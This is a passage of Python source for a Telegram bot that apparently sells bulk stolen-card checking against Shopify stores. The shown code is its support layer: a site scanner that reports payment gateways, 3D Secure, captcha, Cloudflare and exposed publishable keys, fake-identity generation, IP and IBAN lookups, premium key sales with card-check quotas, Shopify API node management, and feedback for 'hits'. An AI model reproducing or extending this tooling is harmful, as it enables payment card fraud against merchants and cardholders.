        captcha = "reCAPTCHA" if "recaptcha" in h else ("hCaptcha" if "hcaptcha" in h else ("Turnstile" if "turnstile" in h else "None"))
        sec_3d = "3D Secure Found ✅" if any(x in h for x in ("3d_secure", "3dsecure", "cardinalcommerce", "cavv")) else "2D / None ❌"
        cf = "Yes ✅" if ("cloudflare" in h or "cloudflare" in server.lower()) else "No"
        pk_keys = list(dict.fromkeys(re.findall(r'pk_(?:live|test)_[A-Za-z0-9_-]{10,}', html)))
        key_line = f"<code>{pk_keys[0][:36]}...</code>" if pk_keys else "None"

        await status_msg.edit(premium_emoji(
            f"🔍 <b>SITE GATEWAY SCAN</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 <b>URL:</b> <code>{url}</code>\n"
            f"📡 <b>HTTP:</b> <code>{status_code}</code> | <b>Server:</b> <code>{server}</code>\n"
            f"🔌 <b>Gateways:</b> <code>{', '.join(gateways) if gateways else 'None'}</code>\n"
            f"🛒 <b>CMS:</b> <code>{', '.join(cms) if cms else 'Unknown'}</code>\n"
            f"🛡️ <b>Cloudflare:</b> <code>{cf}</code> | <b>Captcha:</b> <code>{captcha}</code>\n"
            f"🔐 <b>3DS:</b> <code>{sec_3d}</code>\n"
            f"🔑 <b>Public Key:</b> {key_line}"
        ), parse_mode="html")
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Scan Error: {str(e)[:80]}"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/ip\s+(\S+)'))
async def ip_lookup_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return

    ip_address = event.pattern_match.group(1).strip()
    if not re.match(r'^(\d{1,3}\.){3}\d{1,3}$', ip_address):
        await event.reply(premium_emoji("❌ Invalid IPv4 address!"), parse_mode="html")
        return

    status_msg = await event.reply(premium_emoji(f"🔄 Looking up <code>{ip_address}</code>..."), parse_mode="html")
    try:
        timeout = aiohttp.ClientTimeout(total=12)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f"https://ipinfo.io/{ip_address}/json") as resp:
                data = await resp.json(content_type=None)
        if not isinstance(data, dict) or "ip" not in data:
            await status_msg.edit(premium_emoji("❌ IP info not found!"), parse_mode="html")
            return
        await status_msg.edit(premium_emoji(
            f"🌐 <b>IP LOOKUP</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💡 <b>IP:</b> <code>{data.get('ip', '-')}</code>\n"
            f"🏢 <b>Org/ASN:</b> <code>{data.get('org', '-')}</code>\n"
            f"🏙️ <b>City/Region:</b> <code>{data.get('city', '-')}, {data.get('region', '-')}</code>\n"
            f"🌍 <b>Country:</b> <code>{data.get('country', '-')}</code> | <b>Postal:</b> <code>{data.get('postal', '-')}</code>\n"
            f"📍 <b>Coords:</b> <code>{data.get('loc', '-')}</code> | <b>TZ:</b> <code>{data.get('timezone', '-')}</code>"
        ), parse_mode="html")
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/iban\s+([A-Za-z0-9\s]+)'))
async def iban_lookup_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return

    iban = re.sub(r'\s+', '', event.pattern_match.group(1)).upper()
    if not re.match(r'^[A-Z]{2}\d{2}[A-Z0-9]{10,30}$', iban):
        await event.reply(premium_emoji("❌ Invalid IBAN format!"), parse_mode="html")
        return

    status_msg = await event.reply(premium_emoji(f"🔄 Validating <code>{iban}</code>..."), parse_mode="html")
    try:
        timeout = aiohttp.ClientTimeout(total=12)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f"https://openiban.com/validate/{iban}?getBIC=true&validateBankCode=true") as resp:
                data = await resp.json(content_type=None)
        if not isinstance(data, dict) or not data.get("valid"):
            errs = ", ".join(data.get("messages", [])) if isinstance(data, dict) else "Invalid IBAN"
            await status_msg.edit(premium_emoji(f"❌ <b>Invalid IBAN:</b> <code>{errs}</code>"), parse_mode="html")
            return
        bank = data.get("bankData") or {}
        await status_msg.edit(premium_emoji(
            f"🏦 <b>IBAN VALIDATOR</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💳 <b>IBAN:</b> <code>{iban}</code>\n"
            f"✅ <b>Status:</b> Valid\n"
            f"🏦 <b>Bank:</b> <code>{bank.get('name', 'N/A')}</code>\n"
            f"🔢 <b>Bank Code:</b> <code>{bank.get('bankCode', 'N/A')}</code>\n"
            f"🔑 <b>BIC:</b> <code>{bank.get('bic', 'N/A')}</code>"
        ), parse_mode="html")
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/fake(?:\s+([a-zA-Z]{2}))?$'))
async def fake_identity_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return

    cc_code = (event.pattern_match.group(1) or "us").lower()
    country_map = {
        "us": "english-united-states", "gb": "english-united-kingdom", "in": "hindi-india",
        "ca": "english-canada", "au": "english-australia", "de": "german-germany",
        "fr": "french-france", "es": "spanish-spain", "it": "italian-italy",
        "br": "portuguese-brazil", "ae": "arabic-united-arab-emirates", "sa": "arabic-saudi-arabia",
    }
    slug = country_map.get(cc_code, "english-united-states")
    status_msg = await event.reply(premium_emoji(f"🔄 Generating fake identity (<code>{cc_code.upper()}</code>)..."), parse_mode="html")
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout, headers={"Accept": "application/json"}) as session:
            async with session.get(f"https://api.namefake.com/{slug}/") as resp:
                data = await resp.json(content_type=None)
        if not isinstance(data, dict) or not data.get("name"):
            await status_msg.edit(premium_emoji("❌ Failed to generate identity."), parse_mode="html")
            return
        email = f"{data.get('email_u', 'user')}@{data.get('email_d', 'example.com')}"
        await status_msg.edit(premium_emoji(
            f"👤 <b>FAKE IDENTITY ({cc_code.upper()})</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🪪 <b>Name:</b> <code>{data.get('name', 'N/A')}</code>\n"
            f"📧 <b>Email:</b> <code>{email}</code>\n"
            f"📞 <b>Phone:</b> <code>{data.get('phone_h', 'N/A')}</code>\n"
            f"🏠 <b>Address:</b> <code>{data.get('address', 'N/A')}</code>\n"
            f"🎂 <b>DOB:</b> <code>{data.get('birth_data', 'N/A')}</code>\n"
            f"🌐 <b>IP:</b> <code>{data.get('ipv4', 'N/A')}</code>"
        ), parse_mode="html")
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode="html")

# ============================================================
# ADMIN SHOPIFY API MANAGEMENT (/api, /addapi, /rmapi, /stats)
# ============================================================
async def _build_shopify_api_panel():
    _sync_api_metrics()
    lines = ["🌐 <b>SHOPIFY API NODES</b>\n━━━━━━━━━━━━━━━━━━━━"]
    buttons = []
    for i, api in enumerate(SHOPIFY_APIS, 1):
        st = _api_metrics.get(api, {})
        disabled = api in _disabled_apis
        healthy = st.get("healthy", False)
        if disabled:
            icon, label = "⛔", "DISABLED"
        elif healthy:
            icon, label = "✅", "ONLINE"
        else:
            icon, label = "❌", "OFFLINE"
        lines.append(
            f"{icon} <b>API #{i}:</b> <code>{api}</code>\n"
            f"   ┣ Status: <b>{label}</b>\n"
            f"   ┣ Fails: <code>{st.get('consec_fails', 0)}</code> | OK: <code>{st.get('total_ok', 0)}</code>\n"
            f"   ┗ Latency: <code>{int(st.get('avg_ms', 0))}ms</code>"
        )
        btn_label = f"✅ Enable #{i}" if disabled else f"⛔ Disable #{i}"
        buttons.append([Button.inline(btn_label, f"shapi_toggle:{i}".encode())])
    buttons.append([Button.inline("🔄 Check & Refresh All", b"shapi_refresh")])
    return "\n".join(lines), buttons

@bot.on(events.NewMessage(pattern=r'^/api(?:@\w+)?$'))
async def cmd_shopify_apis(event):
    if not _is_any_admin(event.sender_id):
        return
    msg = await event.reply(premium_emoji("⏳ <b>Checking all Shopify API endpoints...</b>"), parse_mode="html")
    _sync_api_metrics()
    await asyncio.gather(*[check_shopify_api_health(u) for u in SHOPIFY_APIS], return_exceptions=True)
    text, buttons = await _build_shopify_api_panel()
    await msg.edit(premium_emoji(text), buttons=buttons, parse_mode="html")

@bot.on(events.CallbackQuery(pattern=rb"shapi_toggle:(\d+)"))
async def cb_shapi_toggle(event):
    if not is_admin(event.sender_id):
        await event.answer("❌ Admin only!", alert=True)
        return
    _sync_api_metrics()
    idx = int(event.pattern_match.group(1).decode()) - 1
    if idx < 0 or idx >= len(SHOPIFY_APIS):
        await event.answer("❌ Invalid API index!", alert=True)
        return
    api = SHOPIFY_APIS[idx]
    if api in _disabled_apis:
        _disabled_apis.discard(api)
        _api_metrics[api]["healthy"] = True
        _api_metrics[api]["consec_fails"] = 0
        await event.answer(f"✅ API #{idx+1} enabled!", alert=False)
    else:
        if len(SHOPIFY_APIS) - len(_disabled_apis) <= 1:
            await event.answer("⚠️ At least 1 active API required!", alert=True)
            return
        _disabled_apis.add(api)
        await event.answer(f"⛔ API #{idx+1} disabled!", alert=False)
    text, buttons = await _build_shopify_api_panel()
    try:
        await event.edit(premium_emoji(text), buttons=buttons, parse_mode="html")
    except Exception:
        pass

@bot.on(events.CallbackQuery(data=b"shapi_refresh"))
async def cb_shapi_refresh(event):
    if not is_admin(event.sender_id):
        await event.answer("❌ Admin only!", alert=True)
        return
    await event.answer("🔄 Testing endpoints...", alert=False)
    _sync_api_metrics()
    await asyncio.gather(*[check_shopify_api_health(u) for u in SHOPIFY_APIS], return_exceptions=True)
    text, buttons = await _build_shopify_api_panel()
    try:
        await event.edit(premium_emoji(text), buttons=buttons, parse_mode="html")
    except Exception:
        pass

@bot.on(events.NewMessage(pattern=r'^/addapi\s+(.+)'))
async def cmd_add_shopify_api(event):
    if not _is_any_admin(event.sender_id):
        return
    url = event.pattern_match.group(1).strip().rstrip('?')
    if not url.startswith("http"):
        url = f"https://{url}"

    _sync_api_metrics()
    if url in SHOPIFY_APIS:
        await event.reply(premium_emoji(f"⚠️ Already exists:\n<code>{url}</code>"), parse_mode="html")
        return

    msg = await event.reply(premium_emoji(f"⏳ Testing API endpoint:\n<code>{url}</code>"), parse_mode="html")
    ok, ms, info = await check_shopify_api_health(url)
    if not ok:
        await msg.edit(premium_emoji(f"❌ <b>API Offline / Invalid</b>\n<code>{url}</code>\nReason: <code>{info}</code>"), parse_mode="html")
        return

    updated = SHOPIFY_APIS + [url]
    save_shopify_apis(updated)
    _sync_api_metrics()
    await msg.edit(premium_emoji(
        f"✅ <b>Shopify API Added!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🌐 <code>{url}</code>\n"
        f"⏱️ Latency: <code>{ms}ms</code>\n"
        f"📊 Total APIs: <code>{len(SHOPIFY_APIS)}</code>"
    ), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/rmapi\s+(.+)'))
async def cmd_rm_shopify_api(event):
    if not _is_any_admin(event.sender_id):
        return
    target = event.pattern_match.group(1).strip().rstrip('?')
    _sync_api_metrics()

    if target.isdigit():
        idx = int(target) - 1
        if idx < 0 or idx >= len(SHOPIFY_APIS):
            await event.reply(premium_emoji("❌ Invalid API number. Use <code>/api</code> to view numbers."), parse_mode="html")
            return
        url = SHOPIFY_APIS[idx]
    else:
        if not target.startswith("http"):
            target = f"https://{target}"
        url = target
        if url not in SHOPIFY_APIS:
            await event.reply(premium_emoji(f"❌ API not found:\n<code>{url}</code>"), parse_mode="html")
            return

    if len(SHOPIFY_APIS) <= 1:
        await event.reply(premium_emoji("⚠️ Cannot remove the last remaining API!"), parse_mode="html")
        return

    updated = [u for u in SHOPIFY_APIS if u != url]
    save_shopify_apis(updated)
    _sync_api_metrics()
    await event.reply(premium_emoji(
        f"✅ <b>Shopify API Removed!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🗑 <code>{url}</code>\n"
        f"📊 Remaining APIs: <code>{len(SHOPIFY_APIS)}</code>"
    ), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/stats(?:@\w+)?$'))
async def admin_stats_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return
    _sync_api_metrics()
    api_lines = "\n".join(
        f"├─ {'⛔' if u in _disabled_apis else ('✅' if _api_metrics[u]['healthy'] else '❌')} <code>{u}</code> ({int(_api_metrics[u]['avg_ms'])}ms)"
        for u in SHOPIFY_APIS
    )
    msg = (
        f"<b>╭──────────────────────────╮</b>\n"
        f"<b>│    📊 𝘽𝙊𝙏 𝙎𝙏𝘼𝙏𝙄𝙎𝙏𝙄𝘾𝙎    │</b>\n"
        f"<b>╰──────────────────────────╯</b>\n"
        f"<blockquote>"
        f"👥 <b>Users:</b> <code>{len(get_all_users())}</code>  |  💎 <b>Premium:</b> <code>{len(get_file_lines(PREMIUM_FILE))}</code>\n"
        f"🌐 <b>Sites:</b> <code>{len(load_sites())}</code>  |  🔌 <b>Proxies:</b> <code>{len(load_proxies())}</code>\n"
        f"🔑 <b>Keys:</b> <code>{len(get_file_lines(KEYS_FILE))}</code>  |  🚧 <b>Maint:</b> <code>{'ON' if is_maintenance() else 'OFF'}</code>"
        f"</blockquote>\n"
        f"<b>⚡ 𝗦𝗛𝗢𝗣𝗜𝗙𝗬 𝗔𝗣𝗜𝘀 ({len(SHOPIFY_APIS)})</b>\n{api_lines}"
    )
    await event.reply(premium_emoji(msg), parse_mode="html")

# ============================================================
# KEY, REDEEM, PLAN, BROADCAST & MAINTENANCE COMMANDS
# ============================================================
@bot.on(events.NewMessage(pattern=r'^/key\s+(\d+)\s+(\d+)$'))
async def generate_key_cmd(event):
    if event.sender_id not in KEY_ADMINS:
        await event.reply(premium_emoji("❌ <b>Only admins can use this command.</b>"), parse_mode="html")
        return

    try:
        count = int(event.pattern_match.group(1))
        days = int(event.pattern_match.group(2))
        if days < 1 or days > 3650:
            raise ValueError
    except (ValueError, TypeError):
        await event.reply(premium_emoji("❌ <b>Usage:</b> <code>/key 10 30</code> (count days)"), parse_mode="html")
        return

    count = min(max(count, 1), 200)
    keys = [generate_key(days) for _ in range(count)]

    async with aiofiles.open(KEYS_FILE, "a", encoding="utf-8") as f:
        for k in keys:
            await f.write(f"{k}\n")

    keys_text = "\n".join(f"<code>{k}</code>" for k in keys)
    if len(keys_text) > 3500:
        keys_text = keys_text[:3500] + "\n…(truncated — full list in keys.txt)"

    await event.reply(premium_emoji(
        f"✅ <b>{count} KEYS GENERATED ({days} DAYS) 🔥</b>\n"
        f"━━━━━━━━━━━━━━━━━\n{keys_text}\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"<b>Redeem with /redeem KEY_HERE</b>"
    ), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/redeem\s+(.+)'))
async def redeem_cmd(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    user_id = event.sender_id
    key_input = event.pattern_match.group(1).strip().upper()

    keys_list = [k.strip() for k in re.split(r'[\s\n]+', key_input) if k.strip()]
    if len(keys_list) != 1:
        await event.reply(premium_emoji("❌ Ek time pe sirf ek valid key daalo: <code>/redeem KEY_HERE</code>"), parse_mode="html")
        return

    key = keys_list[0]
    processing_msg = await event.reply(premium_emoji("<b>🔄 Verifying your key...</b>"), parse_mode="html")
    result = redeem_key(key, user_id)

    try:
        await processing_msg.delete()
    except Exception:
        pass

    if result == "success":
        expiry = "Active"
        try:
            with open(PREMIUM_FILE, "r", encoding="utf-8") as f:
                for line in f:
                    if str(user_id) in line:
                        _, exp = line.strip().split("|")
                        expiry = exp
                        break
        except Exception:
            pass

        await event.reply(premium_emoji(
            f"<b>🎉 PREMIUM ACTIVATED SUCCESSFULLY! 🎉</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>💎 STATUS: PREMIUM ACTIVE</b>\n"
            f"<b>👤 USER ID: <code>{user_id}</code></b>\n"
            f"<b>⏳ EXPIRY: {expiry}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>🔥 YOUR BENEFITS:</b>\n"
            f"✅ Unlimited Auto Shopify Checks\n"
            f"✅ No Daily Limit (Free: 150)\n"
            f"✅ Bulk Check up to 100k CC\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>👑 Bot By: <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a></b>"
        ), parse_mode="html")
    elif result == "already_premium":
        await event.reply(premium_emoji("⚠️ <b>Apka premium already active hai!</b>\n📊 Check: <code>/plan</code>"), parse_mode="html")
    elif result == "used":
        await event.reply(premium_emoji("❌ <b>Key already use ho chuki hai!</b>\n👑 Fresh Key: <a href=\"tg://user?id=8612511640\">@Ushijima_exe</a>"), parse_mode="html")
    else:
        await event.reply(premium_emoji("❌ <b>Invalid key!</b>\n👑 Fresh Key: <a href=\"tg://user?id=8612511640\">@Ushijima_exe</a>"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/plan(?:@\w+)?$'))
async def plan_cmd(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    user_id = event.sender_id
    try:
        sender = await event.get_sender()
        username = sender.username if sender and sender.username else "No Username"
        first_name = sender.first_name if sender and sender.first_name else "Unknown"
    except Exception:
        username = "Unknown"
        first_name = "Unknown User"

    if is_admin(user_id):
        premium_status = "👑 ADMIN - FULL UNLIMITED ACCESS"
        expiry = "∞ Lifetime Admin"
        status_emoji = "👑"
        daily_used = "∞"
        daily_limit = "∞"
    elif is_premium(user_id):
        premium_status = "💎 PREMIUM USER"
        expiry = "Premium Active"
        status_emoji = "💎"
        daily_used = "∞"
        daily_limit = "∞"
        try:
            with open(PREMIUM_FILE, "r", encoding='utf-8') as f:
                for line in f:
                    if str(user_id) in line:
                        _, exp = line.strip().split("|")
                        expiry = exp.strip()
                        break
        except Exception:
            pass
    else:
        premium_status = "✅ FREE USER"
        expiry = "N/A"
        status_emoji = "✅"
        usage = get_daily_usage(user_id)
        daily_used = f"{usage['cc_count']}"
        daily_limit = "150"

    msg = f"""<b>╭──────────────────────────╮</b>
<b>│   {status_emoji} 𝙋𝙇𝘼𝙉 & 𝙐𝙎𝘼𝙂𝙀 {status_emoji}   │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>👤 𝗡𝗮𝗺𝗲     :</b> {first_name} (@{username})
<b>🆔 𝗨𝘀𝗲𝗿 𝗜𝗗  :</b> <code>{user_id}</code>
<b>💠 𝗦𝘁𝗮𝘁𝘂𝘀   :</b> <b>{premium_status}</b>
<b>⏳ 𝗘𝘅𝗽𝗶𝗿𝘆   :</b> <code>{expiry}</code>
<b>📊 𝗨𝘀𝗮𝗴𝗲    :</b> <code>{daily_used}</code> / <code>{daily_limit}</code> CC
</blockquote>
<b>🔑 𝗥𝗲𝗱𝗲𝗲𝗺 :</b> <code>/redeem KEY_HERE</code>
<b>👑 𝗢𝘄𝗻𝗲𝗿  :</b> <a href="tg://user?id=8612511640">@Ushijima_exe</a>"""

    await event.reply(premium_emoji(msg), parse_mode='html')

def _get_added_channels_and_groups() -> list:
    targets = []
    seen = set()
    for item in (sync_channel_runtime() or []):
        cid = item.get("id") if isinstance(item, dict) else item
        if cid is not None:
            key = str(cid).strip()
            if key and key not in seen:
                seen.add(key)
                targets.append(cid)
    return targets

async def _send_to_added_chats(text: str, file_media=None):
    sent_chats = 0
    failed_chats = 0
    for chat_target in _get_added_channels_and_groups():
        try:
            ent = await _resolve_target_entity(chat_target)
            if file_media is not None:
                await bot.send_message(ent, premium_emoji(text), file=file_media, parse_mode="html")
            else:
                await bot.send_message(ent, premium_emoji(text), parse_mode="html")
            sent_chats += 1
            await asyncio.sleep(0.1)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            try:
                ent = await _resolve_target_entity(chat_target)
                if file_media is not None:
                    await bot.send_message(ent, premium_emoji(text), file=file_media, parse_mode="html")
                else:
                    await bot.send_message(ent, premium_emoji(text), parse_mode="html")
                sent_chats += 1
            except Exception:
                failed_chats += 1
        except Exception:
            failed_chats += 1
    return sent_chats, failed_chats

@bot.on(events.NewMessage(pattern=r'^/broadcast(?:\s+([\s\S]+))?$'))
async def broadcast_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return

    text = (event.pattern_match.group(1) or "").strip()
    reply_msg = await event.get_reply_message() if event.is_reply else None

    if not text and not reply_msg:
        await event.reply(premium_emoji("❌ Usage: <code>/broadcast Your message</code> ya kisi message ko reply karke <code>/broadcast</code> likho."), parse_mode="html")
        return

    users = get_all_users()
    if not users:
        await event.reply(premium_emoji("❌ Koi user nahi mila."), parse_mode="html")
        return

    status_msg = await event.reply(premium_emoji(f"📢 <b>Broadcasting to {len(users)} users...</b>"), parse_mode="html")
    sent = 0
    failed = 0

    for uid in users:
        try:
            if reply_msg:
                caption = premium_emoji(text) if text else (reply_msg.text or "")
                await bot.send_message(uid, caption, file=reply_msg.media, parse_mode="html")
            else:
                await bot.send_message(uid, premium_emoji(f"<b>📢 ANNOUNCEMENT</b>\n━━━━━━━━━━━━━━━━━━━━\n{text}"), parse_mode="html")
            sent += 1
            await asyncio.sleep(0.05)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            try:
                if reply_msg:
                    await bot.send_message(uid, text or (reply_msg.text or ""), file=reply_msg.media, parse_mode="html")
                else:
                    await bot.send_message(uid, premium_emoji(f"<b>📢 ANNOUNCEMENT</b>\n━━━━━━━━━━━━━━━━━━━━\n{text}"), parse_mode="html")
                sent += 1
            except Exception:
                failed += 1
        except Exception:
            failed += 1

    if reply_msg:
        ch_payload = premium_emoji(text) if text else (reply_msg.text or "")
        ch_media = reply_msg.media
    else:
        ch_payload = f"<b>📢 ANNOUNCEMENT</b>\n━━━━━━━━━━━━━━━━━━━━\n{text}"
        ch_media = None

    ch_sent, ch_failed = await _send_to_added_chats(ch_payload, file_media=ch_media)

    await status_msg.edit(premium_emoji(
        f"✅ <b>Broadcast Complete!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📤 <b>Users Sent:</b> <code>{sent}</code> | <b>Failed:</b> <code>{failed}</code>\n"
        f"📣 <b>Channels/Groups Sent:</b> <code>{ch_sent}</code> | <b>Failed:</b> <code>{ch_failed}</code>\n"
        f"👥 <b>Total Users:</b> <code>{len(users)}</code>"
    ), parse_mode="html")

async def _notify_users_about_maintenance(html_msg: str) -> tuple[int, int]:
    recipients = set(get_all_users())
    recipients.add(int(OWNER_ID))
    recipients.add(int(ADMIN_ID))
    for adm_id in KEY_ADMINS:
        try:
            recipients.add(int(adm_id))
        except Exception:
            pass
    sent_u = 0
    failed_u = 0
    for uid in recipients:
        try:
            await bot.send_message(uid, premium_emoji(html_msg), parse_mode="html")
            sent_u += 1
            await asyncio.sleep(0.05)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            try:
                await bot.send_message(uid, premium_emoji(html_msg), parse_mode="html")
                sent_u += 1
            except Exception:
                failed_u += 1
        except Exception:
            failed_u += 1
    return sent_u, failed_u

@bot.on(events.NewMessage(pattern=r'^/maintenance(?:\s+(on|off|status))?$', incoming=True))
async def maintenance_cmd(event):
    if not _is_owner_or_admin(event.sender_id):
        return

    arg = (event.pattern_match.group(1) or "").lower()
    if arg == "on":
        set_maintenance(True)
        maint_on_txt = (
            "<b>╭──────────────────────────╮</b>\n"
            "<b>│  🚧 𝙈𝘼𝙄𝙉𝙏𝙀𝙉𝘼𝙉𝘾𝙀 𝙊𝙉 🚧  │</b>\n"
            "<b>╰──────────────────────────╯</b>\n"
            "<blockquote><b>⚠️ Bot abhi maintenance mein hai. Kuch waqt baad dobara try karo.</b></blockquote>\n"
            f"<b>👑 Owner: <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a></b>"
        )
        status_msg = await event.reply(premium_emoji("⏳ <b>Maintenance ON — Notifying all channels, groups & bot users...</b>"), parse_mode="html")
        ch_s, _ = await _send_to_added_chats(maint_on_txt)
        u_s, u_f = await _notify_users_about_maintenance(maint_on_txt)
        await status_msg.edit(
            premium_emoji(
                f"🚧 <b>Maintenance Mode ON</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📣 <b>Channels/Groups Notified:</b> <code>{ch_s}</code>\n"
                f"👥 <b>Bot Users & Admins Notified:</b> <code>{u_s}</code> (Failed: <code>{u_f}</code>)"
            ),
            parse_mode="html"
        )
    elif arg == "off":
        set_maintenance(False)
        maint_off_txt = (
            "<b>╭──────────────────────────╮</b>\n"
            "<b>│  ✅ 𝙈𝘼𝙄𝙉𝙏𝙀𝙉𝘼𝙉𝘾𝙀 𝙊𝙁𝙁 ✅  │</b>\n"
            "<b>╰──────────────────────────╯</b>\n"
            "<blockquote><b>🚀 Bot wapas live hai! Ab aap bot use kar sakte hain.</b></blockquote>\n"
            f"<b>👑 Owner: <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a></b>"
        )
        status_msg = await event.reply(premium_emoji("⏳ <b>Maintenance OFF — Notifying all channels, groups & bot users...</b>"), parse_mode="html")
        ch_s, _ = await _send_to_added_chats(maint_off_txt)
        u_s, u_f = await _notify_users_about_maintenance(maint_off_txt)
        await status_msg.edit(
            premium_emoji(
                f"✅ <b>Maintenance Mode OFF</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📣 <b>Channels/Groups Notified:</b> <code>{ch_s}</code>\n"
                f"👥 <b>Bot Users & Admins Notified:</b> <code>{u_s}</code> (Failed: <code>{u_f}</code>)"
            ),
            parse_mode="html"
        )
    else:
        state = "ON (Admin Only)" if is_maintenance() else "OFF (Public)"
        await event.reply(premium_emoji(f"🔧 <b>Maintenance Status:</b> <code>{state}</code>\nToggle: <code>/maintenance on</code> | <code>/maintenance off</code>"), parse_mode="html")

# ============================================================
# FEEDBACK SYSTEM (/fb) WITH OWNER APPROVAL & TARGET ROUTING
# ============================================================
_PENDING_FEEDBACKS: dict[str, dict] = {}

def _get_fb_destination_chats() -> list:
    targets = []
    seen = set()
    for item in (sync_channel_runtime() or []):
        cid = item.get("id") if isinstance(item, dict) else item
        if cid is None:
            continue
        if _FB_EXCLUDED_CHAT_ID is not None:
            try:
                if int(str(cid).strip()) == int(_FB_EXCLUDED_CHAT_ID):
                    continue
            except Exception:
                pass
        key = str(cid).strip()
        if key and key not in seen:
            seen.add(key)
            targets.append(cid)
    return targets

async def _send_fb_to_targets(fb_text: str, fb_media=None) -> tuple[int, int]:
    sent_ch = 0
    failed_ch = 0
    formatted = f"<b>💬 𝙉𝙀𝙒 𝙁𝙀𝙀𝘿𝘽𝘼𝘾𝙆</b>\n━━━━━━━━━━━━━━━━━━━━\n{fb_text}" if fb_text else "<b>💬 𝙉𝙀𝙒 𝙁𝙀𝙀𝘿𝘽𝘼𝘾𝙆</b>"
    for chat_target in _get_fb_destination_chats():
        try:
            ent = await _resolve_target_entity(chat_target)
            if fb_media is not None:
                await bot.send_message(ent, premium_emoji(formatted), file=fb_media, parse_mode="html")
            else:
                await bot.send_message(ent, premium_emoji(formatted), parse_mode="html")
            sent_ch += 1
            await asyncio.sleep(0.1)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            try:
                ent = await _resolve_target_entity(chat_target)
                if fb_media is not None:
                    await bot.send_message(ent, premium_emoji(formatted), file=fb_media, parse_mode="html")
                else:
                    await bot.send_message(ent, premium_emoji(formatted), parse_mode="html")
                sent_ch += 1
            except Exception:
                failed_ch += 1
        except Exception:
            failed_ch += 1
    return sent_ch, failed_ch

@bot.on(events.NewMessage(pattern=r'^/fb(?:@\w+)?(?:\s+([\s\S]+))?$'))
async def feedback_cmd(event):
    user_id = event.sender_id
    save_user(user_id)

    if not await gate_user_access(event, require_full_check=True):
        return

    text = (event.pattern_match.group(1) or "").strip()
    reply_msg = await event.get_reply_message() if event.is_reply else None

    media = None
    if getattr(event, "file", None) or getattr(event, "photo", None) or getattr(event, "media", None):
        if not isinstance(getattr(event, "media", None), type(None)):
            media = event.message.media
    if not media and reply_msg and getattr(reply_msg, "media", None):
        media = reply_msg.media

    if not text and reply_msg and (reply_msg.text or reply_msg.message):
        text = (reply_msg.text or reply_msg.message or "").strip()

    if not text and not media:
        await event.reply(
            premium_emoji(
                "❌ <b>Feedback ke saath screenshot ya message bhejo!</b>\n"
                "Example: <code>/fb Hit laga hai!</code> (screenshot ke saath ya photo ko reply karke)"
            ),
            parse_mode="html"
        )
        return

    try:
        sender = await event.get_sender()
        sender_name = sender.first_name or f"User_{user_id}"
    except Exception:
        sender_name = f"User_{user_id}"

    fb_id = secrets.token_hex(6).upper()
    _PENDING_FEEDBACKS[fb_id] = {
        "user_id": user_id,
        "sender_name": sender_name,
        "text": text or "Hit Screenshot Feedback",
        "media": media,
        "approved": False,
    }

    safe_sender = str(sender_name).replace("<", "&lt;").replace(">", "&gt;")
    owner_preview = (
        f"<b>📥 𝙉𝙀𝙒 𝙁𝙀𝙀𝘿𝘽𝘼𝘾𝙆 𝙁𝙊𝙍 𝘼𝙋𝙋𝙍𝙊𝙑𝘼𝙇</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>👤 User:</b> <a href=\"tg://user?id={user_id}\">{safe_sender}</a> (<code>{user_id}</code>)\n"
        f"<b>📝 Message:</b> {(_PENDING_FEEDBACKS[fb_id]['text'])}\n"
